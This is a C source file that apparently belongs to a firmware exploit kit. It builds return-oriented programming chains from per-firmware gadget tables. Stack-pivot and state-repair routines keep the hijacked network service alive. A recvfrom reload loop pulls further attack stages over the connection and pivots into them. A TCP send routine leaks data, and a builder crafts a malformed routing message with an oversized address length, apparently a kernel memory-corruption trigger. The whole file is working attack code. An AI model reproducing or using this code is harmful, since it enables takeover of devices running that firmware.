#include "bp_rop.h"
#include <stdlib.h>
#include <string.h>

/* ── Shorthands for the bound firmware tables ── */
#define LCF (r->f->lc)
#define LKF (r->f->lk)
#define SNF (r->f->sn)

static uint64_t _lc(const bp_rop *r, uint64_t o) { return r->LC + o; }
static uint64_t _lkv(const bp_rop *r, uint64_t off) { return r->LK_base + off; }
static uint64_t _n(const bp_rop *r, uint64_t o) { return r->N + o; }

void bp_rop_init(bp_rop *r, const bp_fw_t *f, uint64_t N, uint64_t LC,
                 uint64_t LK_base, uint64_t base, uint64_t conn_fd_loc) {
    memset(r, 0, sizeof(*r));
    bp_buf_init(&r->buf);
    r->f = f; r->N = N; r->LC = LC; r->LK_base = LK_base; r->base = base;
    r->conn_fd_loc = (conn_fd_loc == BP_ROP_DEFAULT_FD)
                     ? N + f->sn->buf_recv + 0x1000 : conn_fd_loc;
}

void bp_rop_free(bp_rop *r) {
    bp_buf_free(&r->buf);
    free(r->links);
    r->links = NULL; r->nlinks = r->caplinks = 0;
}

size_t   bp_rop_pos(const bp_rop *r) { return r->buf.len; }
uint64_t bp_rop_addr(const bp_rop *r, size_t off) { return r->base + off; }
size_t   bp_rop_target(const bp_rop *r) { return r->buf.len + 8; }

void bp_rop_qw(bp_rop *r, uint64_t v) { bp_le64(&r->buf, v); }
void bp_rop_nop(bp_rop *r) { bp_rop_qw(r, _lc(r, LCF->ret)); }
void bp_rop_pop_rdi(bp_rop *r, uint64_t v) { bp_rop_qw(r, _lc(r, LCF->pop_rdi)); bp_rop_qw(r, v); }
void bp_rop_pop_rsi(bp_rop *r, uint64_t v) { bp_rop_qw(r, _lc(r, LCF->pop_rsi)); bp_rop_qw(r, v); }
void bp_rop_pop_rcx(bp_rop *r, uint64_t v) { bp_rop_qw(r, _lc(r, LCF->pop_rcx)); bp_rop_qw(r, v); }
void bp_rop_pop_rax(bp_rop *r, uint64_t v) { bp_rop_qw(r, _lc(r, LCF->pop_rax)); bp_rop_qw(r, v); }
void bp_rop_store(bp_rop *r) { bp_rop_qw(r, _lc(r, LCF->store)); }
void bp_rop_pivot(bp_rop *r) { bp_rop_qw(r, _lc(r, LCF->pivot)); }

void bp_rop_pop_rdx(bp_rop *r, uint64_t v) {
    if (bp_present(LCF->pop_rdx)) {
        bp_rop_qw(r, _lc(r, LCF->pop_rdx)); bp_rop_qw(r, v);
    } else if (bp_present(LCF->mov_rdx_rsi)) {
        bp_rop_qw(r, _lc(r, LCF->pop_rsi)); bp_rop_qw(r, v);
        bp_rop_qw(r, _lc(r, LCF->mov_rdx_rsi));
    } else {
        r->error = 1;  /* No RDX-loading gadget for this firmware */
    }
}

void bp_rop_set_args(bp_rop *r, uint64_t a1, uint64_t a2, uint64_t a3) {
    bp_rop_pop_rdi(r, a1);
    if (!bp_present(LCF->pop_rdx)) { bp_rop_pop_rdx(r, a3); bp_rop_pop_rsi(r, a2); }
    else { bp_rop_pop_rsi(r, a2); bp_rop_pop_rdx(r, a3); }
}
void bp_rop_set_args4(bp_rop *r, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4) {
    bp_rop_set_args(r, a1, a2, a3);
    bp_rop_pop_rcx(r, a4);
}

void bp_rop_set_r8(bp_rop *r, uint64_t value) {
    if (bp_present(LKF->mov_r8_rbx_call_r14)) {
        bp_rop_qw(r, _lkv(r, LKF->pop_rbx_r14));
        bp_rop_qw(r, value);
        bp_rop_qw(r, _lc(r, LCF->pop_rdi));              /* r14 = trash eater */
        bp_rop_qw(r, _lkv(r, LKF->mov_r8_rbx_call_r14));
    } else if (bp_present(LCF->mov_r8_rbx_call_rax)) {
        bp_rop_qw(r, _lc(r, LCF->pop_rbx_r14));
        bp_rop_qw(r, value);
        bp_rop_qw(r, 0);                                 /* r14 = don't care */
        bp_rop_pop_rax(r, _lc(r, LCF->pop_rdi));         /* rax = trash eater */
        bp_rop_qw(r, _lc(r, LCF->mov_r8_rbx_call_rax));
    } else {
        r->error = 1;  /* No R8-loading gadget available */
    }
}

void bp_rop_align(bp_rop *r) {
    if ((bp_rop_pos(r) / 8) % 2 == 0) bp_rop_nop(r);
}

void bp_rop_call_lk(bp_rop *r, uint64_t lk_off) { bp_rop_qw(r, _lkv(r, lk_off)); }
void bp_rop_call_n(bp_rop *r, uint64_t n_off) { bp_rop_qw(r, _n(r, n_off)); }

void bp_rop_notif(bp_rop *r, uint64_t addr) {
    bp_rop_align(r); bp_rop_pop_rdi(r, addr); bp_rop_call_n(r, SNF->sendnotif);
}
size_t bp_rop_notif_slot(bp_rop *r) {
    bp_rop_align(r);
    size_t slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_call_n(r, SNF->sendnotif);
    return slot;
}
void bp_rop_sleep(bp_rop *r, uint64_t us) {
    bp_rop_align(r); bp_rop_pop_rdi(r, us); bp_rop_call_n(r, SNF->plt_usleep);
}

void bp_rop_phase0(bp_rop *r) {
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_call_lk(r, LKF->pipe2);
    bp_rop_pop_rdi(r, 0); bp_rop_pop_rsi(r, 0); bp_rop_call_lk(r, LKF->pipe2);
    bp_rop_repair_net_state(r);
}

void bp_rop_repair_timer_mgr(bp_rop *r) {
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, r->N + SNF->timer_mgr + 8);
    bp_rop_store(r);
}

void bp_rop_repair_net_state(bp_rop *r) {
    uint64_t N = r->N;
    uint64_t LOAD = r->LC + LCF->load_rdi;
    uint64_t tmr = SNF->timer_mgr;
    uint64_t sh = SNF->session_head;

    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, N + tmr + 8);  bp_rop_store(r);   /* timer_mgr head */
    bp_rop_pop_rdi(r, N + tmr + 0x10); bp_rop_store(r);
    bp_rop_pop_rdi(r, N + tmr + 0x18); bp_rop_store(r);
    bp_rop_pop_rdi(r, N + sh);        bp_rop_store(r);
    bp_rop_pop_rdi(r, N + sh + 8);    bp_rop_store(r);
    bp_rop_pop_rdi(r, N + 0x50008);   bp_rop_store(r);
    bp_rop_pop_rdi(r, N + 0x50010);   bp_rop_store(r);
    for (uint64_t off = sh; off < sh + 0x58; off += 8) {
        bp_rop_pop_rdi(r, N + off); bp_rop_store(r);
    }
    bp_rop_pop_rax(r, N + SNF->buf_recv);
    bp_rop_pop_rdi(r, N + SNF->data_start);
    bp_rop_store(r);

    /* Unlock mutex via self-modifying store. */
    bp_rop_pop_rdi(r, N + SNF->sync_obj_ptr);
    bp_rop_qw(r, LOAD);
    size_t unlock_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set(r, unlock_slot, bp_rop_addr(r, bp_rop_pos(r) + 8));
    bp_rop_pop_rdi(r, 0);
    bp_rop_qw(r, N + SNF->plt_pthread_mutex_unlock);
    /* Signal condvar. */
    bp_rop_align(r);
    bp_rop_pop_rdi(r, N + SNF->sync_obj_ptr);
    bp_rop_qw(r, LOAD);
    size_t sig_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set(r, sig_slot, bp_rop_addr(r, bp_rop_pos(r) + 8));
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, 1);
    bp_rop_qw(r, N + SNF->sync_signal);
}

void bp_rop_call5_lk(bp_rop *r, uint64_t lk_off, uint64_t a1, uint64_t a2,
                     uint64_t a3, uint64_t a4) {
    bp_rop_pop_rdi(r, a1); bp_rop_pop_rsi(r, a2);
    bp_rop_pop_rdx(r, a3); bp_rop_pop_rcx(r, a4);
    bp_rop_call_lk(r, lk_off);
}

void bp_rop_sysctlbyname_read(bp_rop *r, uint64_t name_addr, uint64_t out_addr,
                              uint64_t lenp_addr) {
    bp_rop_align(r);
    bp_rop_call5_lk(r, LKF->sysctlbyname, name_addr, out_addr, lenp_addr, 0);
}

void bp_rop_sysctlbyname_write(bp_rop *r, uint64_t name_addr, uint64_t val_addr) {
    bp_rop_align(r);
    bp_rop_set_r8(r, 4);
    bp_rop_pop_rdi(r, name_addr); bp_rop_pop_rsi(r, 0);
    bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, val_addr);
    bp_rop_call_lk(r, LKF->sysctlbyname);
}

void bp_rop_sysctl_read(bp_rop *r, uint64_t mib_addr, uint64_t miblen,
                        uint64_t out_addr, uint64_t lenp_addr) {
    bp_rop_align(r);
    bp_rop_pop_rdi(r, mib_addr); bp_rop_pop_rsi(r, miblen);
    bp_rop_pop_rdx(r, out_addr); bp_rop_pop_rcx(r, lenp_addr);
    bp_rop_call_lk(r, LKF->sysctl_mib);
}

void bp_rop_ioctl_n(bp_rop *r, uint64_t fd, uint64_t request, uint64_t arg) {
    bp_rop_align(r);
    bp_rop_pop_rdi(r, fd); bp_rop_pop_rsi(r, request); bp_rop_pop_rdx(r, arg);
    bp_rop_call_n(r, SNF->plt_ioctl);
}

void bp_rop_aio_multi_wait_mode0(bp_rop *r, uint64_t ids_addr, uint64_t nids,
                                 uint64_t states_addr, uint64_t timeout_addr) {
    bp_rop_align(r);
    bp_rop_set_r8(r, timeout_addr);
    bp_rop_pop_rax(r, 0x297);          /* SYS_aio_multi_wait */
    bp_rop_pop_rdi(r, ids_addr);
    bp_rop_pop_rsi(r, nids);
    bp_rop_pop_rdx(r, states_addr);
    bp_rop_pop_rcx(r, 0);              /* mode = 0 → R10 */
    bp_rop_qw(r, _lkv(r, LKF->clean_syscall));
}

void bp_rop_halt(bp_rop *r) {
    size_t dummy_off = bp_rop_pos(r);
    bp_rop_nop(r);
    bp_rop_sleep(r, 0x7FFFFFFF);
    size_t frame_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pivot(r);
    size_t frame_off = bp_rop_zeros_blk(r, 0x40);
    bp_rop_set(r, frame_slot, bp_rop_addr(r, frame_off));
    bp_rop_set(r, frame_off + 0x38, bp_rop_addr(r, dummy_off));
    r->has_ending = 1;
}

void bp_rop_exit_thread(bp_rop *r) {
    if ((bp_rop_pos(r) / 8) % 2 == 0) bp_rop_nop(r);
    bp_rop_pop_rax(r, 431);            /* SYS_thr_exit */
    bp_rop_pop_rdi(r, 0);
    bp_rop_qw(r, _lkv(r, LKF->clean_syscall));
    r->has_ending = 1;
}

void bp_rop_exit_thread_clean(bp_rop *r) {
    uint64_t LOAD = r->LC + LCF->load_rdi;
    uint64_t sh = SNF->session_head;
    static const uint64_t fd_deltas[] = {0x30, 0x34, 0x38};
    for (int i = 0; i < 3; i++) {
        bp_rop_pop_rdi(r, r->N + sh + fd_deltas[i]);
        bp_rop_qw(r, LOAD);
        size_t fd_slot = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0);
        bp_rop_store(r);
        bp_rop_align(r);
        bp_rop_set(r, fd_slot, bp_rop_addr(r, bp_rop_pos(r) + 8));
        bp_rop_pop_rdi(r, 0);
        bp_rop_call_lk(r, LKF->close);
    }
    bp_rop_pop_rax(r, 0);
    static const uint64_t deltas[] = {0x30, 0x38, 0x40, 0x48, 0x50};
    for (int i = 0; i < 5; i++) { bp_rop_pop_rdi(r, r->N + sh + deltas[i]); bp_rop_store(r); }
    bp_rop_align(r); bp_rop_call_n(r, SNF->signal_eventloop);
    bp_rop_align(r); bp_rop_call_n(r, SNF->thread_exit);
    r->has_ending = 1;
}

size_t bp_rop_tcp_send(bp_rop *r, uint64_t length) {
    uint64_t conn_fd_loc = r->conn_fd_loc;
    bp_rop_align(r);
    size_t mcpy_dst = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, conn_fd_loc);
    bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SNF->plt_memcpy);

    size_t tcp_fd = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    size_t buf_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_pop_rdx(r, length);
    bp_rop_call_lk(r, LKF->write);

    bp_rop_set(r, mcpy_dst, bp_rop_addr(r, tcp_fd));
    return buf_slot;
}

void bp_rop_reload_loop(bp_rop *r, uint64_t dest, uint64_t size,
                        uint64_t conn_fd_loc, uint64_t pre_sleep_us,
                        size_t *recv_slot_out, size_t *pivot_slot_out) {
    if (conn_fd_loc == BP_ROP_DEFAULT_FD) conn_fd_loc = r->conn_fd_loc;
    if (pre_sleep_us) bp_rop_sleep(r, pre_sleep_us);

    bp_rop_align(r);
    size_t mcpy_dst = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, conn_fd_loc);
    bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SNF->plt_memcpy);

    bp_rop_align(r);
    bp_rop_set_r8(r, 0);
    bp_rop_pop_rax(r, 0x1D);           /* SYS_recvfrom */
    size_t rd_fd = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    size_t rsi_recv = bp_rop_pos(r) + 8;
    bp_rop_pop_rsi(r, 0);
    bp_rop_pop_rdx(r, size);
    bp_rop_pop_rcx(r, 0x40);           /* MSG_WAITALL → R10 */
    bp_rop_qw(r, _lkv(r, LKF->clean_syscall));

    size_t pivot_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pivot(r);

    bp_rop_set(r, mcpy_dst, bp_rop_addr(r, rd_fd));
    bp_rop_set(r, rsi_recv, dest);
    bp_rop_set(r, pivot_slot, dest);
    r->has_ending = 1;
    if (recv_slot_out) *recv_slot_out = rsi_recv;
    if (pivot_slot_out) *pivot_slot_out = pivot_slot;
}

void bp_rop_reload_loop_selected(bp_rop *r, uint64_t size, uint64_t conn_fd_loc,
                                 size_t source_slots_out[2]) {
    if (conn_fd_loc == BP_ROP_DEFAULT_FD) conn_fd_loc = r->conn_fd_loc;
    size_t dest_slots[2];
    for (int i = 0; i < 2; i++) {
        bp_rop_align(r);
        dest_slots[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rdi(r, 0);
        source_slots_out[i] = bp_rop_pos(r) + 8;
        bp_rop_pop_rsi(r, 0);
        bp_rop_pop_rdx(r, 8);
        bp_rop_call_n(r, SNF->plt_memcpy);
    }
    size_t recv_slot, pivot_slot;
    bp_rop_reload_loop(r, 0, size, conn_fd_loc, 0, &recv_slot, &pivot_slot);
    bp_rop_set(r, dest_slots[0], bp_rop_addr(r, recv_slot));
    bp_rop_set(r, dest_slots[1], bp_rop_addr(r, pivot_slot));
}

/* ── data placement ── */
static void pad8(bp_rop *r) { while (r->buf.len % 8) bp_u8(&r->buf, 0); }

size_t bp_rop_place(bp_rop *r, const void *data, size_t n) {
    pad8(r);
    size_t off = r->buf.len;
    bp_append(&r->buf, data, n);
    pad8(r);
    return off;
}
size_t bp_rop_place_qw(bp_rop *r, uint64_t v) {
    pad8(r);
    size_t off = r->buf.len;
    bp_rop_qw(r, v);
    return off;
}
size_t bp_rop_zeros_blk(bp_rop *r, size_t n) {
    pad8(r);
    size_t off = r->buf.len;
    bp_zeros(&r->buf, n);
    pad8(r);
    return off;
}
size_t bp_rop_store_slot(bp_rop *r) {
    size_t off = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_store(r);
    return off;
}

void bp_rop_set(bp_rop *r, size_t off, uint64_t v) { bp_set_le64(&r->buf, off, v); }

void bp_rop_link(bp_rop *r, size_t s, size_t t) {
    if (r->nlinks == r->caplinks) {
        size_t nc = r->caplinks ? r->caplinks * 2 : 16;
        bp_link *p = (bp_link *)realloc(r->links, nc * sizeof(bp_link));
        if (!p) abort();
        r->links = p; r->caplinks = nc;
    }
    r->links[r->nlinks].s = s;
    r->links[r->nlinks].t = t;
    r->nlinks++;
}

const uint8_t *bp_rop_build(bp_rop *r, int auto_ending, size_t *len_out) {
    if (auto_ending && !r->has_ending) bp_rop_exit_thread_clean(r);
    for (size_t i = 0; i < r->nlinks; i++)
        bp_rop_set(r, r->links[i].s, bp_rop_addr(r, r->links[i].t));
    if (len_out) *len_out = r->buf.len;
    return r->buf.data;
}

/* ── module helpers ── */
void bp_rtm_get(uint8_t m[0x1EF]) {
    memset(m, 0, 0x1EF);
    bp_wle16(m + 0x00, 0x98);
    m[0x02] = 5;                       /* RTM_VERSION */
    m[0x03] = 4;                       /* RTM_GET */
    bp_wle32(m + 0x0C, 0x01 | 0x40);   /* RTA_DST | RTA_AUTHOR */
    bp_wle32(m + 0x14, 0x1234);
    m[0x98] = 0x58;                    /* DST sin_len */
    m[0x99] = BP_AF_INET;
    bp_wle32(m + 0x9C, 0x0100007F);
    bp_wle16(m + 0x00, 0x98 + 0x58);
    m[0xF0] = 0xFF;                    /* AUTHOR sin_len */
    m[0xF1] = 28;                      /* AF_INET6 */
    bp_wle16(m + 0x00, 0x98 + 0x58 + 0xFF);
}

size_t bp_wrap(uint8_t *dst, size_t cap, const uint8_t *chain, size_t chain_len,
               uint64_t base_addr) {
    size_t total = 0x50 + chain_len;
    if (cap < total) abort();
    memset(dst, 0, 0x50);
    bp_wle64(dst + 0x38, base_addr + 0x48);
    memcpy(dst + 0x50, chain, chain_len);
    return total;
}
